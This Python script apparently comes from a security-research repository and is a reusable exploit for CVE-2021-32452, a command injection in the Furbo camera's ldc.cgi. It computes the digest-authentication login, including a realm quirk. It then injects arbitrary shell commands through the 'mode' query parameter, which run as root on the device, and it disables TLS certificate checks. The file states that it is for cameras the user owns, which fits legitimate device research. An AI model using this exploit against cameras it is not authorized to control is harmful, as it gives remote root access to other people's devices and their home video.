#!/usr/bin/env python3
# SPDX-License-Identifier: AGPL-3.0-or-later
"""Reusable ldc.cgi command runner for a Furbo 2.5T/3 you own.

Authenticated control-CGI access over HTTPS, via the digest login (realm quirk: the
server challenges `ambarella` but credentials are computed against `ycam.com`). This
reaches CVE-2021-32452 (ldc.cgi command injection) on affected firmware and runs as root.

AUTHORIZATION: use only on a camera you own, on a network you control. See the repo
README's "Ethics & legal" section. Config comes from .env (never hardcode secrets):
    FURBO_IP, FURBO_USER (default admin), FURBO_PASS, FURBO_WEB_REALM (default ycam.com)

Import and call run("<shell cmd>") -> cleaned stdout, or:  python tools/furbo_cgi.py id
"""
import hashlib, os, re, ssl, socket, time, urllib.parse, urllib.request, urllib.error, uuid

def _load_env():
    """Minimal .env loader (repo root), without extra deps. Real os.environ wins."""
    root = os.path.join(os.path.dirname(__file__), os.pardir)
    path = os.path.join(root, ".env")
    if os.path.isfile(path):
        for line in open(path):
            line = line.strip()
            if not line or line.startswith("#") or "=" not in line:
                continue
            k, v = line.split("=", 1)
            os.environ.setdefault(k.strip(), v.strip())

_load_env()
HOST  = os.environ.get("FURBO_IP", "")
USER  = os.environ.get("FURBO_USER", "admin")
PASS  = os.environ.get("FURBO_PASS", "")
REALM = os.environ.get("FURBO_WEB_REALM", "ycam.com")
BASE  = f"https://{HOST}:443"
TIMEOUT = 15

def md5(s): return hashlib.md5(s.encode()).hexdigest()
HA1 = md5(f"{USER}:{REALM}:{PASS}")

def _ctx():
    c = ssl.create_default_context(); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
    return c

def _parse(h):
    return {m.group(1).lower(): m.group(2) for m in re.finditer(r'(\w+)="?([^",]+)"?', h)}

def _auth(path):
    try:
        urllib.request.urlopen(urllib.request.Request(BASE + path), timeout=TIMEOUT, context=_ctx())
        return None
    except urllib.error.HTTPError as e:
        if e.code != 401:
            raise
        c = _parse(e.headers.get("WWW-Authenticate", ""))
    nonce, qop, opaque = c.get("nonce", ""), c.get("qop", ""), c.get("opaque")
    cn, nc = uuid.uuid4().hex[:16], "00000001"
    ha2 = md5(f"GET:{path}")
    resp = md5(f"{HA1}:{nonce}:{nc}:{cn}:auth:{ha2}") if qop else md5(f"{HA1}:{nonce}:{ha2}")
    p = [f'username="{USER}"', f'realm="{REALM}"', f'nonce="{nonce}"', f'uri="{path}"',
         f'response="{resp}"', 'algorithm=MD5']
    if qop:
        p += ['qop=auth', f'nc={nc}', f'cnonce="{cn}"']
    if opaque:
        p += [f'opaque="{opaque}"']
    return "Digest " + ", ".join(p)

def run(cmd, settle=3):
    """Run a shell command on the camera as root; return cleaned stdout.
    Responses may be HTTP 500 / timeout yet still have executed."""
    if not HOST or not PASS:
        raise SystemExit("Set FURBO_IP and FURBO_PASS in .env first.")
    path = "/cgi-bin/ldc.cgi?mode=;" + urllib.parse.quote(cmd, safe="") + ";"
    try:
        a = _auth(path)
    except (urllib.error.URLError, socket.timeout, ssl.SSLError) as e:
        return f"<challenge err: {e}>"
    time.sleep(2)
    req = urllib.request.Request(BASE + path)
    req.add_header("Authorization", a)
    try:
        out = urllib.request.urlopen(req, timeout=TIMEOUT, context=_ctx()).read(2048).decode("latin1")
    except urllib.error.HTTPError as e:
        try:
            out = f"<HTTP {e.code}>\n" + e.read(2048).decode("latin1")
        except Exception:
            out = f"<HTTP {e.code}>"
    except (urllib.error.URLError, socket.timeout, ssl.SSLError) as e:
        out = f"<timeout/err: {e}>"
    time.sleep(settle)
    return "\n".join(l for l in out.splitlines()
                     if "test_ldc" not in l and "unknown option" not in l).strip()

if __name__ == "__main__":
    import sys
    print(run(" ".join(sys.argv[1:]) or "id"))
